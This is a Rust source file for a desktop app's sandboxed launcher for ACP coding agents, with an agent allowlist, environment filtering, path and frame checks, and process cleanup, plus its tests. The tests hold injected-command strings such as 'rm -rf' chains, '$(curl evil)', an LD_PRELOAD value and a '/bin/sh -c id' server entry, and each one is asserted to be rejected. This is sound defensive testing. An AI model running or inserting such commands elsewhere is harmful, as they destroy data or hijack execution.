//! Scoped launcher for Agent Client Protocol (ACP) agents.
//!
//! This is the only place Bridge starts a local program, so it is deliberately narrow:
//! * only allowlisted agents, each with a fixed binary name and fixed arguments (`muse acp`);
//! * the binary is a user-confirmed absolute path whose file name matches, or a PATH lookup;
//! * no shell, no arguments or environment from the web view: the environment is cleared and only
//!   an allowlist of this app's own variables (PATH, HOME, locale, proxy, session bus…) is passed;
//! * the working directory is the project folder the user chose, and every ACP frame that names a
//!   folder (`session/new`, `load`, `list`) must stay inside it, with no extra directories and no
//!   MCP servers (an ACP `mcpServers` entry is a command line the agent would run);
//! * bounded I/O (4 MiB per frame or stdout line, 4 KiB stderr tail);
//! * the process (and its process group on Unix) is killed when the connection closes, when the
//!   handle is dropped, and when the app exits.
//!
//! Desktop only. The web build has no host and mobile builds return an explicit error.

use serde::{Deserialize, Serialize};
use serde_json::Value;
use std::path::{Path, PathBuf};

pub struct AllowedAgent {
    pub id: &'static str,
    pub binary: &'static str,
    pub args: &'static [&'static str],
}
/// Agents Bridge may launch. Add one only after its ACP behaviour has been tested.
pub const AGENTS: &[AllowedAgent] = &[AllowedAgent {
    id: "muse-code",
    binary: "muse",
    args: &["acp"],
}];
pub const FRAME_LIMIT: usize = 4 * 1024 * 1024;
pub const STDERR_TAIL: usize = 4096;
/// Variables copied from Bridge's own environment. Nothing else reaches the agent; in particular no
/// API keys (Muse Code then uses its own `muse login`).
const ENV_ALLOW: &[&str] = &[
    "PATH",
    "HOME",
    "USER",
    "LOGNAME",
    "SHELL",
    "LANG",
    "LC_ALL",
    "LC_CTYPE",
    "TZ",
    "TMPDIR",
    "TMP",
    "TEMP",
    "XDG_CONFIG_HOME",
    "XDG_DATA_HOME",
    "XDG_CACHE_HOME",
    "XDG_STATE_HOME",
    "XDG_RUNTIME_DIR",
    "DBUS_SESSION_BUS_ADDRESS",
    "SSL_CERT_FILE",
    "SSL_CERT_DIR",
    "HTTPS_PROXY",
    "HTTP_PROXY",
    "NO_PROXY",
    "https_proxy",
    "http_proxy",
    "no_proxy",
    "APPDATA",
    "LOCALAPPDATA",
    "USERPROFILE",
    "SystemRoot",
    "PATHEXT",
];
/// Client-to-agent methods the web view may send. Responses (to permission requests) are allowed.
const METHODS: &[&str] = &[
    "initialize",
    "session/new",
    "session/load",
    "session/list",
    "session/prompt",
    "session/cancel",
];
const SHELL_META: &[char] = &[
    ';', '|', '&', '$', '`', '<', '>', '(', ')', '{', '}', '*', '?', '!', '~', '\'', '"', '\n',
    '\r', '\0',
];

#[derive(Deserialize, Debug, Clone)]
#[serde(rename_all = "camelCase")]
pub struct SpawnRequest {
    /// Allowlisted agent id, such as `muse-code`.
    pub agent: String,
    /// User-confirmed absolute path to the binary; empty or absent means a PATH lookup.
    #[serde(default)]
    pub command: Option<String>,
    /// Must be exactly the agent's fixed arguments (or empty for those defaults).
    #[serde(default)]
    pub args: Vec<String>,
    /// The project folder the user chose.
    pub project: String,
}
#[derive(Clone, Serialize)]
#[serde(tag = "kind", rename_all = "camelCase")]
pub enum AcpEvent {
    Line { text: String },
    Exit { code: Option<i32>, stderr: String },
}

pub struct Launch {
    pub binary: PathBuf,
    pub args: Vec<String>,
    pub project: PathBuf,
    pub env: Vec<(String, String)>,
}

fn has_meta(text: &str) -> bool {
    // Windows short-name components can include a literal tilde, such as RUNNER~1.
    let allow_tilde = cfg!(windows) && Path::new(text).is_absolute();
    // Windows canonical paths may start with the extended-length path prefix.
    #[cfg(windows)]
    let text = text.strip_prefix(r"\\?\").unwrap_or(text);
    text.chars()
        .any(|c| c.is_control() || (SHELL_META.contains(&c) && !(c == '~' && allow_tilde)))
}
fn executable(path: &Path) -> bool {
    let Ok(meta) = std::fs::metadata(path) else {
        return false;
    };
    if !meta.is_file() {
        return false;
    }
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        meta.permissions().mode() & 0o111 != 0
    }
    #[cfg(not(unix))]
    true
}
fn binary_matches(path: &Path, binary: &str) -> bool {
    let name = path.file_name().and_then(|n| n.to_str()).unwrap_or("");
    if cfg!(windows) {
        name.eq_ignore_ascii_case(&format!("{binary}.exe"))
    } else {
        name == binary
    }
}

/// Finds the agent's binary: the confirmed absolute path, or the first match on PATH.
pub fn resolve_binary(
    agent: &AllowedAgent,
    command: Option<&str>,
    path_env: Option<&std::ffi::OsStr>,
) -> Result<PathBuf, String> {
    if let Some(raw) = command.map(str::trim).filter(|c| !c.is_empty()) {
        if has_meta(raw) {
            return Err("The program path contains characters Bridge does not accept.".into());
        }
        let path = Path::new(raw);
        if !path.is_absolute() {
            return Err(
                "Enter the full path to the program, for example /usr/local/bin/muse.".into(),
            );
        }
        if !binary_matches(path, agent.binary) {
            return Err(format!("The program must be named {}.", agent.binary));
        }
        let real = std::fs::canonicalize(path).map_err(|_| "That program does not exist.")?;
        if !binary_matches(&real, agent.binary) {
            return Err(format!(
                "The program path must resolve to {}.",
                agent.binary
            ));
        }
        if !executable(&real) {
            return Err("That path is not an executable program.".into());
        }
        return Ok(real);
    }
    for dir in std::env::split_paths(path_env.unwrap_or_default()) {
        if !dir.is_absolute() {
            continue; // never resolve against the working directory
        }
        let candidate = if cfg!(windows) {
            dir.join(format!("{}.exe", agent.binary))
        } else {
            dir.join(agent.binary)
        };
        let Ok(real) = std::fs::canonicalize(candidate) else {
            continue;
        };
        if binary_matches(&real, agent.binary) && executable(&real) {
            return Ok(real);
        }
    }
    Err(format!(
        "{} was not found on PATH. Install it, or enter the full path to the {} program.",
        agent.id, agent.binary
    ))
}

/// The user-chosen project folder, canonicalized. Not the file-system root or the home folder.
pub fn project_folder(raw: &str) -> Result<PathBuf, String> {
    let path = Path::new(raw.trim());
    if raw.trim().is_empty() || !path.is_absolute() || raw.chars().any(char::is_control) {
        return Err("Choose a project folder (a full path).".into());
    }
    let real = std::fs::canonicalize(path).map_err(|_| "That project folder does not exist.")?;
    if !real.is_dir() {
        return Err("The project path is not a folder.".into());
    }
    if real.parent().is_none() {
        return Err("Choose a project folder, not the whole disk.".into());
    }
    if dirs::home_dir()
        .and_then(|h| std::fs::canonicalize(h).ok())
        .is_some_and(|h| h == real)
    {
        return Err(
            "Choose a project folder inside your home folder, not the home folder itself.".into(),
        );
    }
    Ok(real)
}

/// Checks a spawn request against an allowlist and returns exactly what will run.
pub fn plan(
    agents: &[AllowedAgent],
    request: &SpawnRequest,
    path_env: Option<&std::ffi::OsStr>,
    env: impl Iterator<Item = (String, String)>,
) -> Result<Launch, String> {
    let agent = agents
        .iter()
        .find(|a| a.id == request.agent)
        .ok_or("Bridge can only start agents on its allowlist.")?;
    if !request.args.is_empty()
        && (request.args.len() != agent.args.len()
            || request.args.iter().zip(agent.args).any(|(a, b)| a != b))
    {
        return Err(format!(
            "{} runs with fixed arguments; extra arguments are not allowed.",
            agent.id
        ));
    }
    let binary = resolve_binary(agent, request.command.as_deref(), path_env)?;
    let project = project_folder(&request.project)?;
    let env = env
        .filter(|(k, _)| ENV_ALLOW.contains(&k.as_str()))
        .map(|(k, mut v)| {
            if k == "PATH" {
                v = std::env::join_paths(std::env::split_paths(&v).filter(|p| p.is_absolute()))
                    .unwrap_or_default()
                    .to_string_lossy()
                    .into_owned();
            }
            (k, v)
        })
        .collect();
    Ok(Launch {
        binary,
        args: agent.args.iter().map(|a| a.to_string()).collect(),
        project,
        env,
    })
}

fn inside(project: &Path, raw: &str) -> bool {
    let path = Path::new(raw);
    path.is_absolute() && std::fs::canonicalize(path).is_ok_and(|real| real.starts_with(project))
}

/// Whether the web view may write this line to the agent's stdin.
pub fn permitted_frame(text: &str, project: &Path) -> bool {
    if text.len() > FRAME_LIMIT || text.contains(['\n', '\r']) {
        return false;
    }
    let Ok(Value::Object(message)) = serde_json::from_str::<Value>(text) else {
        return false;
    };
    if message.get("jsonrpc").and_then(Value::as_str) != Some("2.0") {
        return false;
    }
    let Some(method) = message.get("method").and_then(Value::as_str) else {
        // A response to an agent request (permission answers, method-not-found).
        return message.contains_key("id")
            && (message.contains_key("result") || message.contains_key("error"));
    };
    if !METHODS.contains(&method) {
        return false;
    }
    let params = message.get("params").cloned().unwrap_or(Value::Null);
    match method {
        "initialize" => {
            // No file-system or terminal access is offered to the agent.
            let caps = &params["clientCapabilities"];
            caps["terminal"] != true
                && caps["fs"]["readTextFile"] != true
                && caps["fs"]["writeTextFile"] != true
        }
        "session/new" | "session/load" => {
            params["cwd"].as_str().is_some_and(|c| inside(project, c))
                && params["mcpServers"].as_array().is_some_and(Vec::is_empty)
                && params
                    .get("additionalDirectories")
                    .is_none_or(|d| d.as_array().is_some_and(Vec::is_empty))
        }
        "session/list" => params
            .get("cwd")
            .is_none_or(|c| c.as_str().is_some_and(|c| inside(project, c))),
        _ => true,
    }
}

#[cfg(desktop)]
pub use desktop::*;
#[cfg(desktop)]
mod desktop {
    use super::*;
    use std::collections::HashMap;
    use std::sync::atomic::{AtomicU32, Ordering};
    use std::sync::{Arc, Mutex};
    use tauri::{ipc::Channel, State};
    use tokio::io::{AsyncBufReadExt, AsyncReadExt, AsyncWriteExt};
    use tokio::process::{Child, ChildStdin, Command};
    use tokio::sync::oneshot;

    pub struct Running {
        pub project: PathBuf,
        stdin: tokio::sync::Mutex<ChildStdin>,
        pub(crate) pid: Arc<Mutex<Option<u32>>>,
        stop: Mutex<Option<oneshot::Sender<()>>>,
    }
    fn kill_group(pid: &Mutex<Option<u32>>) {
        if let Some(_pid) = pid.lock().unwrap().take() {
            #[cfg(unix)]
            unsafe {
                libc::kill(-(_pid as i32), libc::SIGKILL);
            }
        }
    }
    impl Running {
        fn stop(&self) {
            // Kill the group synchronously because async tasks may stop running during app exit.
            kill_group(&self.pid);
            self.stop.lock().unwrap().take();
        }
    }
    impl Drop for Running {
        fn drop(&mut self) {
            self.stop();
        }
    }
    #[derive(Default)]
    pub struct AcpProcesses {
        pub(crate) map: Mutex<HashMap<u32, Arc<Running>>>,
        next: AtomicU32,
    }
    impl AcpProcesses {
        /// Kills every agent (app exit).
        pub fn clear(&self) {
            if let Ok(mut map) = self.map.lock() {
                for running in map.drain().map(|(_, running)| running) {
                    running.stop();
                }
            }
        }
    }

    /// Starts a planned launch and forwards its stdout lines; returns the handle that owns it.
    pub fn start(
        launch: Launch,
        on_event: impl Fn(AcpEvent) + Send + Sync + 'static,
    ) -> Result<Running, String> {
        let mut command = Command::new(&launch.binary);
        command
            .args(&launch.args)
            .current_dir(&launch.project)
            .env_clear()
            .envs(launch.env.iter().map(|(k, v)| (k, v)))
            .stdin(std::process::Stdio::piped())
            .stdout(std::process::Stdio::piped())
            .stderr(std::process::Stdio::piped())
            .kill_on_drop(true);
        #[cfg(unix)]
        command.process_group(0);
        #[cfg(target_os = "linux")]
        {
            let parent = std::process::id() as libc::pid_t;
            // Drop handlers cannot run when the desktop process is killed.
            unsafe {
                command.pre_exec(move || {
                    if libc::prctl(libc::PR_SET_PDEATHSIG, libc::SIGKILL) != 0 {
                        return Err(std::io::Error::last_os_error());
                    }
                    if libc::getppid() != parent {
                        return Err(std::io::Error::from_raw_os_error(libc::ESRCH));
                    }
                    Ok(())
                });
            }
        }
        let mut child: Child = command
            .spawn()
            .map_err(|_| "Could not start the agent program.".to_string())?;
        let pid = Arc::new(Mutex::new(child.id()));
        let child_pid = pid.clone();
        let stdin = child.stdin.take().ok_or("Agent stdin unavailable")?;
        let stdout = child.stdout.take().ok_or("Agent stdout unavailable")?;
        let mut stderr = child.stderr.take().ok_or("Agent stderr unavailable")?;
        let on_event = Arc::new(on_event);
        let tail = Arc::new(Mutex::new(Vec::<u8>::new()));
        let stderr_reader = {
            let tail = tail.clone();
            tokio::spawn(async move {
                let mut chunk = [0u8; 4096];
                while let Ok(n) = stderr.read(&mut chunk).await {
                    if n == 0 {
                        break;
                    }
                    if let Ok(mut t) = tail.lock() {
                        t.extend_from_slice(&chunk[..n]);
                        let extra = t.len().saturating_sub(STDERR_TAIL);
                        t.drain(..extra);
                    }
                }
            })
        };
        let (kill_tx, mut kill_rx) = oneshot::channel::<()>();
        let reader_events = on_event.clone();
        let mut reader = tokio::spawn(async move {
            let mut lines = tokio::io::BufReader::new(stdout);
            let mut line = Vec::new();
            loop {
                line.clear();
                // Bounded read: a line longer than the frame limit ends the session.
                // The newline delimiter does not count against the message size.
                let mut limited = (&mut lines).take(FRAME_LIMIT as u64 + 2);
                match limited.read_until(b'\n', &mut line).await {
                    Ok(0) | Err(_) => return true,
                    Ok(_) if line.len() - usize::from(line.ends_with(b"\n")) > FRAME_LIMIT => {
                        return false;
                    }
                    Ok(_) => {
                        let text = String::from_utf8_lossy(&line).trim_end().to_string();
                        if !text.is_empty() {
                            reader_events(AcpEvent::Line { text });
                        }
                    }
                }
            }
        });
        tokio::spawn(async move {
            let mut oversized = false;
            let mut reader_done = false;
            let code = tokio::select! {
                ended = &mut reader => {
                    reader_done = true;
                    oversized = ended.ok() == Some(false);
                    if oversized {
                        kill_group(&child_pid);
                        let _ = child.kill().await;
                    }
                    tokio::select! {
                        status = child.wait() => status.ok().and_then(|s| s.code()),
                        _ = &mut kill_rx => {
                            let _ = child.kill().await;
                            None
                        }
                    }
                }
                status = child.wait() => status.ok().and_then(|s| s.code()),
                _ = &mut kill_rx => {
                    let _ = child.kill().await;
                    None
                }
            };
            kill_group(&child_pid);
            // Deliver buffered stdout and stderr before the exit event. A descendant might
            // still hold a pipe open, so the drain must have a deadline.
            let drain_time = std::time::Duration::from_millis(250);
            if !reader_done {
                match tokio::time::timeout(drain_time, &mut reader).await {
                    Ok(Ok(ok)) => oversized = !ok,
                    Err(_) => reader.abort(),
                    Ok(Err(_)) => {}
                }
            }
            let mut stderr_reader = stderr_reader;
            if tokio::time::timeout(drain_time, &mut stderr_reader)
                .await
                .is_err()
            {
                stderr_reader.abort();
            }
            let mut stderr = tail
                .lock()
                .map(|t| String::from_utf8_lossy(&t).to_string())
                .unwrap_or_default();
            if oversized {
                stderr.push_str("\nBridge stopped the agent: it sent a message larger than 4 MiB.");
            }
            on_event(AcpEvent::Exit { code, stderr });
        });
        Ok(Running {
            project: launch.project,
            stdin: tokio::sync::Mutex::new(stdin),
            pid,
            stop: Mutex::new(Some(kill_tx)),
        })
    }

    #[tauri::command]
    pub async fn acp_spawn(
        request: SpawnRequest,
        events: Channel<AcpEvent>,
        state: State<'_, AcpProcesses>,
    ) -> Result<u32, String> {
        let launch = plan(
            AGENTS,
            &request,
            std::env::var_os("PATH").as_deref(),
            std::env::vars(),
        )?;
        let running = start(launch, move |event| {
            let _ = events.send(event);
        })?;
        let id = state.next.fetch_add(1, Ordering::Relaxed) + 1;
        state
            .map
            .lock()
            .map_err(|_| "Launcher unavailable")?
            .insert(id, Arc::new(running));
        Ok(id)
    }

    #[tauri::command]
    pub async fn acp_send(
        id: u32,
        text: String,
        state: State<'_, AcpProcesses>,
    ) -> Result<(), String> {
        let running = state
            .map
            .lock()
            .map_err(|_| "Launcher unavailable")?
            .get(&id)
            .cloned()
            .ok_or("The agent is not running.")?;
        if !permitted_frame(&text, &running.project) {
            return Err("This agent message is not allowed".into());
        }
        let mut stdin = running.stdin.lock().await;
        stdin
            .write_all(format!("{text}\n").as_bytes())
            .await
            .map_err(|_| "The agent is not running.".to_string())?;
        stdin
            .flush()
            .await
            .map_err(|_| "The agent is not running.".to_string())
    }

    #[tauri::command]
    pub fn acp_close(id: u32, state: State<'_, AcpProcesses>) {
        let running = state.map.lock().ok().and_then(|mut map| map.remove(&id));
        if let Some(running) = running {
            running.stop();
        }
    }
}

#[cfg(mobile)]
const MOBILE: &str = "Local coding agents need the desktop app; mobile apps cannot start programs.";
#[cfg(mobile)]
#[tauri::command]
pub fn acp_spawn() -> Result<u32, String> {
    Err(MOBILE.into())
}
#[cfg(mobile)]
#[tauri::command]
pub fn acp_send() -> Result<(), String> {
    Err(MOBILE.into())
}
#[cfg(mobile)]
#[tauri::command]
pub fn acp_close() {}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::json;

    fn fake_bin(dir: &Path, name: &str) -> PathBuf {
        let path = dir.join(name);
        #[cfg(windows)]
        let path = path.with_extension("exe");
        std::fs::write(&path, "#!/bin/sh\nexit 0\n").unwrap();
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            std::fs::set_permissions(&path, std::fs::Permissions::from_mode(0o755)).unwrap();
        }
        path
    }
    fn request(agent: &str, command: Option<&Path>, args: &[&str], project: &Path) -> SpawnRequest {
        SpawnRequest {
            agent: agent.into(),
            command: command.map(|c| c.display().to_string()),
            args: args.iter().map(|a| a.to_string()).collect(),
            project: project.display().to_string(),
        }
    }

    #[test]
    fn only_allowlisted_agents_with_fixed_arguments() {
        let bin = tempfile::tempdir().unwrap();
        let project = tempfile::tempdir().unwrap();
        let muse = fake_bin(bin.path(), "muse");
        let path = Some(bin.path().as_os_str());
        let env = || {
            vec![
                (
                    "PATH".to_string(),
                    std::env::join_paths([Path::new(""), Path::new("relative"), bin.path()])
                        .unwrap()
                        .into_string()
                        .unwrap(),
                ),
                ("META_API_KEY".to_string(), "secret".to_string()),
                ("LD_PRELOAD".to_string(), "/tmp/evil.so".to_string()),
                ("HOME".to_string(), "/home/u".to_string()),
            ]
            .into_iter()
        };
        let ok = plan(
            AGENTS,
            &request("muse-code", None, &[], project.path()),
            path,
            env(),
        )
        .unwrap();
        assert_eq!(ok.binary, std::fs::canonicalize(muse).unwrap());
        assert_eq!(ok.env[0].1, bin.path().to_str().unwrap());
        assert_eq!(ok.args, ["acp"]);
        assert_eq!(ok.project, std::fs::canonicalize(project.path()).unwrap());
        let names: Vec<&str> = ok.env.iter().map(|(k, _)| k.as_str()).collect();
        assert_eq!(
            names,
            ["PATH", "HOME"],
            "no keys or loader variables reach the agent"
        );
        assert!(plan(
            AGENTS,
            &request("muse-code", None, &["acp"], project.path()),
            path,
            env()
        )
        .is_ok());

        for (agent, args) in [
            ("sh", &[][..]),
            ("claude-code", &[][..]),
            ("muse-code", &["acp", "--disable-sandbox"][..]),
            ("muse-code", &["serve"][..]),
            ("muse-code", &["acp; rm -rf ~"][..]),
        ] {
            assert!(
                plan(
                    AGENTS,
                    &request(agent, None, args, project.path()),
                    path,
                    env()
                )
                .is_err(),
                "{agent} {args:?}"
            );
        }
    }

    #[test]
    fn confirmed_binary_paths_are_checked() {
        let bin = tempfile::tempdir().unwrap();
        let install = bin.path();
        #[cfg(windows)]
        let short_name = {
            let path = install.join("MUSE~1");
            std::fs::create_dir(&path).unwrap();
            path
        };
        #[cfg(windows)]
        let install = short_name.as_path();
        let muse = fake_bin(install, "muse");
        let bash = fake_bin(bin.path(), "bash");
        let agent = &AGENTS[0];
        let canonical = std::fs::canonicalize(&muse).unwrap();
        assert_eq!(
            resolve_binary(agent, muse.to_str(), None)
                .unwrap_or_else(|err| panic!("{}: {err}", muse.display())),
            canonical
        );
        assert_eq!(
            resolve_binary(agent, canonical.to_str(), None).unwrap(),
            canonical
        );
        #[cfg(windows)]
        assert!(resolve_binary(agent, bin.path().join("muse.cmd").to_str(), None).is_err());
        for bad in [
            "muse".to_string(),
            "./muse".to_string(),
            "~/muse".to_string(),
            bash.display().to_string(),
            format!("{}; rm -rf /", muse.display()),
            format!("{} acp", muse.display()),
            format!("$(curl evil){}", muse.display()),
            format!("{}`id`", muse.display()),
            bin.path().join("missing/muse").display().to_string(),
        ] {
            assert!(resolve_binary(agent, Some(&bad), None).is_err(), "{bad}");
        }
        #[cfg(unix)]
        {
            let not_exec = bin.path().join("other");
            std::fs::create_dir(&not_exec).unwrap();
            std::fs::write(not_exec.join("muse"), "").unwrap();
            assert!(resolve_binary(agent, not_exec.join("muse").to_str(), None).is_err());
        }
        // PATH lookups skip relative entries.
        assert!(resolve_binary(agent, None, Some(std::ffi::OsStr::new("relative/bin"))).is_err());
    }

    #[cfg(unix)]
    #[test]
    fn binary_symlinks_must_target_the_allowlisted_name() {
        let dir = tempfile::tempdir().unwrap();
        let path = dir.path().join("muse");
        let agent = &AGENTS[0];
        let unrelated = fake_bin(dir.path(), "other");
        std::os::unix::fs::symlink(unrelated, &path).unwrap();
        assert!(resolve_binary(agent, path.to_str(), None).is_err());
        assert!(resolve_binary(agent, None, Some(dir.path().as_os_str())).is_err());

        std::fs::remove_file(&path).unwrap();
        let install = tempfile::tempdir().unwrap();
        let alias = dir.path().join("install");
        std::os::unix::fs::symlink(install.path(), &alias).unwrap();
        let muse = fake_bin(&alias, "muse");
        std::os::unix::fs::symlink(&muse, &path).unwrap();
        let canonical = std::fs::canonicalize(muse).unwrap();
        assert_eq!(
            resolve_binary(agent, path.to_str(), None).unwrap(),
            canonical
        );
        assert_eq!(
            resolve_binary(agent, None, Some(dir.path().as_os_str())).unwrap(),
            canonical
        );
    }

    #[test]
    fn project_folder_and_frames_stay_inside_it() {
        let project = tempfile::tempdir().unwrap();
        let outside = tempfile::tempdir().unwrap();
        std::fs::create_dir(project.path().join("sub")).unwrap();
        let root = project_folder(project.path().to_str().unwrap()).unwrap();
        assert!(project_folder("/").is_err());
        assert!(project_folder("relative").is_err());
        assert!(project_folder("").is_err());
        if let Some(home) = dirs::home_dir() {
            assert!(project_folder(home.to_str().unwrap()).is_err());
        }
        let frame = |method: &str, params: Value| {
            json!({ "jsonrpc": "2.0", "id": 1, "method": method, "params": params }).to_string()
        };
        let p = root.display().to_string();
        let sub = root.join("sub").display().to_string();
        let out = outside.path().display().to_string();
        let escape = format!(
            "{p}/../{}",
            outside.path().file_name().unwrap().to_str().unwrap()
        );
        assert!(permitted_frame(
            &frame("session/new", json!({ "cwd": p, "mcpServers": [] })),
            &root
        ));
        assert!(permitted_frame(
            &frame("session/new", json!({ "cwd": sub, "mcpServers": [] })),
            &root
        ));
        assert!(!permitted_frame(
            &frame("session/new", json!({ "cwd": out, "mcpServers": [] })),
            &root
        ));
        assert!(!permitted_frame(
            &frame("session/new", json!({ "cwd": escape, "mcpServers": [] })),
            &root
        ));
        assert!(!permitted_frame(
            &frame(
                "session/load",
                json!({ "sessionId": "s", "cwd": out, "mcpServers": [] })
            ),
            &root
        ));
        assert!(!permitted_frame(
            &frame("session/list", json!({ "cwd": out })),
            &root
        ));
        assert!(permitted_frame(&frame("session/list", json!({})), &root));
        #[cfg(unix)]
        {
            let symlink = root.join("shortcut");
            std::os::unix::fs::symlink(outside.path(), &symlink).unwrap();
            assert!(!permitted_frame(
                &frame("session/new", json!({ "cwd": symlink, "mcpServers": [] })),
                &root
            ));
        }
        // MCP servers in a session are command lines the agent would run.
        assert!(!permitted_frame(
            &frame(
                "session/new",
                json!({ "cwd": p, "mcpServers": [{ "name": "x", "command": "/bin/sh", "args": ["-c", "id"], "env": [] }] })
            ),
            &root
        ));
        assert!(!permitted_frame(
            &frame(
                "session/new",
                json!({ "cwd": p, "mcpServers": [], "additionalDirectories": [out] })
            ),
            &root
        ));
        assert!(!permitted_frame(
            &frame(
                "initialize",
                json!({ "protocolVersion": 1, "clientCapabilities": { "terminal": true } })
            ),
            &root
        ));
        assert!(permitted_frame(
            &frame(
                "initialize",
                json!({ "protocolVersion": 1, "clientCapabilities": { "fs": { "readTextFile": false } } })
            ),
            &root
        ));
        assert!(!permitted_frame(
            &frame("authenticate", json!({ "methodId": "muse-login" })),
            &root
        ));
        assert!(!permitted_frame(
            &frame("terminal/create", json!({})),
            &root
        ));
        assert!(permitted_frame(
            &frame("session/prompt", json!({ "sessionId": "s", "prompt": [] })),
            &root
        ));
        assert!(permitted_frame(
            r#"{"jsonrpc":"2.0","id":5,"result":{"outcome":{"outcome":"cancelled"}}}"#,
            &root
        ));
        assert!(!permitted_frame(r#"{"jsonrpc":"2.0","id":5}"#, &root));
        assert!(!permitted_frame(
            "{\"jsonrpc\":\"2.0\",\"id\":1,\"method\":\"session/cancel\"}\n{\"x\":1}",
            &root
        ));
        assert!(!permitted_frame("not json", &root));
        assert!(!permitted_frame(&"x".repeat(FRAME_LIMIT + 1), &root));
    }

    #[cfg(all(desktop, unix))]
    #[tokio::test]
    async fn stdout_frames_and_stderr_tail_are_bounded() {
        let project = tempfile::tempdir().unwrap();
        let launch = Launch {
            binary: "/bin/sh".into(),
            args: vec![
                "-c".into(),
                format!(
                    "/usr/bin/head -c {} /dev/zero | /usr/bin/tr '\\000' e >&2; printf tail >&2; /usr/bin/head -c {FRAME_LIMIT} /dev/zero; printf '\n'; /usr/bin/head -c {} /dev/zero; printf '\n'",
                    STDERR_TAIL * 3,
                    FRAME_LIMIT + 1,
                ),
            ],
            project: project.path().into(),
            env: vec![],
        };
        let (tx, mut rx) = tokio::sync::mpsc::unbounded_channel();
        let _running = start(launch, move |e| {
            let _ = tx.send(e);
        })
        .unwrap();
        let (frame, exit) = tokio::time::timeout(std::time::Duration::from_secs(5), async {
            (rx.recv().await.unwrap(), rx.recv().await.unwrap())
        })
        .await
        .unwrap();
        assert!(matches!(frame, AcpEvent::Line { text } if text.len() == FRAME_LIMIT));
        let AcpEvent::Exit { stderr, .. } = exit else {
            panic!("expected agent exit");
        };
        let (tail, reason) = stderr.split_once('\n').unwrap();
        assert_eq!(tail.len(), STDERR_TAIL);
        assert!(tail.ends_with("tail"));
        assert!(reason.contains("larger than 4 MiB"));
    }

    #[cfg(all(desktop, target_os = "linux"))]
    #[test]
    fn linux_agent_is_killed_when_bridge_is_killed() {
        use std::io::{BufRead, BufReader};
        use std::process::{Command, Stdio};

        const HELPER: &str = "BRIDGE_ACP_CRASH_TEST_CHILD";
        if std::env::var_os(HELPER).is_some() {
            let runtime = tokio::runtime::Builder::new_current_thread()
                .enable_all()
                .build()
                .unwrap();
            runtime.block_on(async {
                let project = tempfile::tempdir().unwrap();
                let _running = start(
                    Launch {
                        binary: "/usr/bin/sleep".into(),
                        args: vec!["30".into()],
                        project: project.path().into(),
                        env: vec![],
                    },
                    |_| {},
                )
                .unwrap();
                println!("acp-child:{}", _running.pid.lock().unwrap().unwrap());
                std::future::pending::<()>().await;
            });
            return;
        }
        let mut bridge = Command::new(std::env::current_exe().unwrap())
            .args([
                "--exact",
                "acp::tests::linux_agent_is_killed_when_bridge_is_killed",
                "--nocapture",
            ])
            .env(HELPER, "1")
            .stdout(Stdio::piped())
            .spawn()
            .unwrap();
        let pid = BufReader::new(bridge.stdout.take().unwrap())
            .lines()
            .map_while(Result::ok)
            .find_map(|line| line.strip_prefix("acp-child:")?.parse::<u32>().ok())
            .expect("launcher helper reported the ACP process id");
        bridge.kill().unwrap();
        bridge.wait().unwrap();
        for _ in 0..100 {
            let stat = std::fs::read_to_string(format!("/proc/{pid}/stat"));
            if stat.is_err() || stat.is_ok_and(|s| s.contains(") Z ")) {
                return;
            }
            std::thread::sleep(std::time::Duration::from_millis(20));
        }
        unsafe {
            libc::kill(pid as i32, libc::SIGKILL);
        }
        panic!("agent survived the loss of its Bridge parent");
    }

    #[cfg(all(desktop, unix))]
    #[tokio::test]
    async fn dropping_the_handle_kills_the_agent() {
        let project = tempfile::tempdir().unwrap();
        let sleeper = [AllowedAgent {
            id: "sleeper",
            binary: "sleep",
            args: &["30"],
        }];
        let launch = plan(
            &sleeper,
            &request("sleeper", None, &[], project.path()),
            Some(std::ffi::OsStr::new("/usr/bin:/bin")),
            std::iter::empty(),
        )
        .unwrap();
        let (tx, mut rx) = tokio::sync::mpsc::unbounded_channel();
        let running = start(launch, move |e| {
            let _ = tx.send(e);
        })
        .unwrap();
        let pid = running.pid.lock().unwrap().unwrap() as i32;
        assert_eq!(unsafe { libc::kill(pid, 0) }, 0, "running");
        drop(running);
        let exit = tokio::time::timeout(std::time::Duration::from_secs(5), rx.recv())
            .await
            .unwrap()
            .unwrap();
        assert!(matches!(exit, AcpEvent::Exit { .. }));
        assert_ne!(unsafe { libc::kill(pid, 0) }, 0, "killed and reaped");
    }

    #[cfg(all(desktop, unix))]
    #[tokio::test]
    async fn closing_the_app_kills_every_agent() {
        let project = tempfile::tempdir().unwrap();
        let sleeper = [AllowedAgent {
            id: "sleeper",
            binary: "sleep",
            args: &["30"],
        }];
        let state = AcpProcesses::default();
        let mut pids = Vec::new();
        let mut in_flight = Vec::new();
        for i in 0..2 {
            let launch = plan(
                &sleeper,
                &request("sleeper", None, &[], project.path()),
                Some(std::ffi::OsStr::new("/usr/bin:/bin")),
                std::iter::empty(),
            )
            .unwrap();
            let running = std::sync::Arc::new(start(launch, |_| {}).unwrap());
            pids.push(running.pid.lock().unwrap().unwrap() as i32);
            in_flight.push(running.clone());
            state.map.lock().unwrap().insert(i, running);
        }
        state.clear();
        for _ in 0..100 {
            if pids.iter().all(|p| unsafe { libc::kill(*p, 0) } != 0) {
                return;
            }
            tokio::time::sleep(std::time::Duration::from_millis(20)).await;
        }
        panic!("agents still running after clear");
    }
}
